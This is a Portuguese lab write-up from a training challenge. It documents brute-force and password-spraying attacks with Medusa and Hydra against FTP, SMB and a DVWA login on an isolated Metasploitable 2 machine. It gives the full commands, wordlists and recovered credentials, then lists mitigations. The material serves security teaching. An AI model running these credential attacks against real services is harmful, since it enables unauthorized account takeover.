> 🆕 **Novo desafio:** [Ransomware, Keylogger e Estratégias de Defesa (Python defensivo)](./desafio-malwares-defesa-python/README.md) — estudo conceitual das ameaças, reflexão sobre defesa e ferramentas defensivas em Python (monitor de integridade SHA-256 e analisador de logs), com testes automatizados.
> 🛡️ **Novo desafio (DIO Agent):** [DIO Agent — Mentor de Cibersegurança](./dio-agent-ciberseguranca/README.md) — especialização do DIO Agent com skill vulnerability-analysis, base security-basics.md, ajustes em persona.md e AGENTS.md, e laboratório de SQL Injection antes/depois com testes automatizados.

# Desafio DIO — Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux

## Objetivo

Demonstrar, num ambiente de laboratório isolado e para fins educacionais, como realizar ataques de força bruta e password spraying contra serviços vulneráveis (FTP, SMB e um formulário web), identificar credenciais fracas, validar o acesso obtido e, por fim, listar recomendações de mitigação.

## Aviso ético e legal

Todo o procedimento foi executado em um laboratório **próprio e isolado** (rede Host-only no VirtualBox), entre uma máquina atacante (Kali Linux) e uma máquina alvo (Metasploitable 2), **sem qualquer conexão com redes de terceiros ou a internet**.

Técnicas de brute force só devem ser usadas em sistemas próprios ou com autorização explícita por escrito.

## Ambiente do laboratório

| Papel | Sistema | Observação |
|-------|---------|------------|
| Atacante | Kali Linux (VirtualBox) | Máquina de onde partem os comandos |
| Alvo | Metasploitable 2 | IP `192.168.56.101` |
| Rede | Host-only (isolada) | Sem rota para a internet |
| Ferramentas | nmap, Medusa, enum4linux, Hydra | Já presentes no Kali |

## Passo 1 — Reconhecimento da rede

Descobrir o IP da interface Host-only e confirmar conectividade com o alvo.

```bash
ifconfig
ping -c 4 192.168.56.101
```

![ifconfig](./images/01-ifconfig.png)

![ping](./images/02-ping.png)

## Passo 2 — Varredura de portas e serviços (nmap)

```bash
nmap -sV 192.168.56.101
```

Serviços encontrados no alvo:

| Porta | Serviço | Versão |
|-------|---------|--------|
| 21/tcp | FTP | vsftpd 2.3.4 |
| 22/tcp | SSH | OpenSSH 4.7p1 |
| 80/tcp | HTTP | Apache 2.2.8 (DVWA em `/dvwa/`) |
| 139/tcp e 445/tcp | Samba | 3.x |

![nmap](./images/03-nmap.png)

## Passo 3 — Preparação das wordlists

```bash
mkdir brute-force-medusa && cd brute-force-medusa
printf 'root\nadmin\nmsfadmin\nuser\nservice\npostgres\n' > usuarios.txt
printf '123456\npassword\nmsfadmin\nadmin\nuser\nservice\nletmein\nroot\n' > senhas.txt
cat usuarios.txt senhas.txt
```

![mkdir](./images/04-mkdir.png)

![printf usuarios](./images/05-printf-usuarios.png)

![printf senhas](./images/06-printf-senhas.png)

![wordlists](./images/07-wordlists.png)

## Passo 4 — Brute force no FTP com Medusa

```bash
medusa -h 192.168.56.101 -U usuarios.txt -P senhas.txt -M ftp
```

**Flags usadas:**

- `-h` — alvo
- `-U` — arquivo de usuários
- `-P` — arquivo de senhas
- `-M` — módulo (`ftp`)

**Credenciais válidas encontradas (`ACCOUNT FOUND`):**

- `msfadmin:msfadmin`
- `user:user`
- `service:service`

![medusa ftp 1](./images/08-medusa-ftp-1.png)

![medusa ftp 2](./images/08-medusa-ftp-2.png)

![medusa ftp 3](./images/08-medusa-ftp-3.png)

![medusa ftp 4](./images/08-medusa-ftp-4.png)

## Passo 5 — Enumeração de usuários no SMB (enum4linux)

```bash
enum4linux -U 192.168.56.101
```

Lista os usuários locais do alvo via SMB, úteis para direcionar o ataque seguinte.

![enum4linux 1](./images/09-enum4linux-1.png)

![enum4linux 2](./images/09-enum4linux-2.png)

## Passo 6 — Password spraying no SMB com Medusa

Testar **uma** senha conhecida contra **vários** usuários (password spraying), usando `-p` (senha única, minúsculo) em vez de `-P` (arquivo).

```bash
medusa -h 192.168.56.101 -U usuarios.txt -p msfadmin -M smbnt
```

**Resultado:** `msfadmin:msfadmin` válido, com acesso ao compartilhamento `ADMIN$`.

![medusa smb 1](./images/10-medusa-smb-1.png)

![medusa smb 2](./images/10-medusa-smb-2.png)

## Passo 7 — Brute force em formulário web (DVWA) com Hydra

Alvo: formulário de login da DVWA em `http://192.168.56.101/dvwa/login.php`.

```bash
hydra -t 1 -l admin -P senhas.txt 192.168.56.101 http-post-form "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed"
```

### Troubleshooting

O Apache antigo (2.2.8) do Metasploitable **não suporta muitas conexões simultâneas**. Sem `-t 1`, o Hydra retorna erro `cannot connect`. Foi necessário usar `-t 1` (uma tentativa por vez) para o ataque concluir.

![DVWA login page](./images/11-dvwa-login.png)

![hydra tentativa](./images/12-hydra-dvwa-1.png)

![hydra erro cannot connect](./images/12-hydra-dvwa-2-erro.png)

![hydra sucesso admin:password](./images/12-hydra-dvwa-3-sucesso.png)

**Credencial encontrada:** `admin:password`.

## Passo 8 — Validação do acesso

Login manual na DVWA com `admin` / `password`, confirmando a mensagem **"You have logged in as 'admin'"**.

![DVWA login preenchido](./images/13-dvwa-login-preenchido.png)

![DVWA logado como admin](./images/14-dvwa-logado.png)

## Recomendações de mitigação

- Políticas de senha fortes e complexas; proibir senhas padrão/óbvias (`msfadmin`, `user`, `service`, `password`, `123456`).
- Bloqueio de conta após N tentativas falhas (account lockout) e uso de fail2ban.
- Autenticação multifator (MFA) onde possível.
- Rate limiting e CAPTCHA em formulários de login web.
- Desabilitar serviços desnecessários (ex.: FTP) e atualizar software desatualizado (vsftpd 2.3.4 e Apache 2.2.8 são antigos e vulneráveis).
- Monitoramento e alertas de tentativas de login anômalas (logs, SIEM).
- Segmentação de rede e restrição de acesso a serviços administrativos (SMB/`ADMIN$`).

## Conclusão

O laboratório demonstrou como senhas fracas e serviços desatualizados tornam um sistema trivialmente comprometível por força bruta, reforçando a importância das mitigações acima.

---

*Desafio DIO — laboratório educacional isolado (Kali + Metasploitable 2 em rede Host-only).*
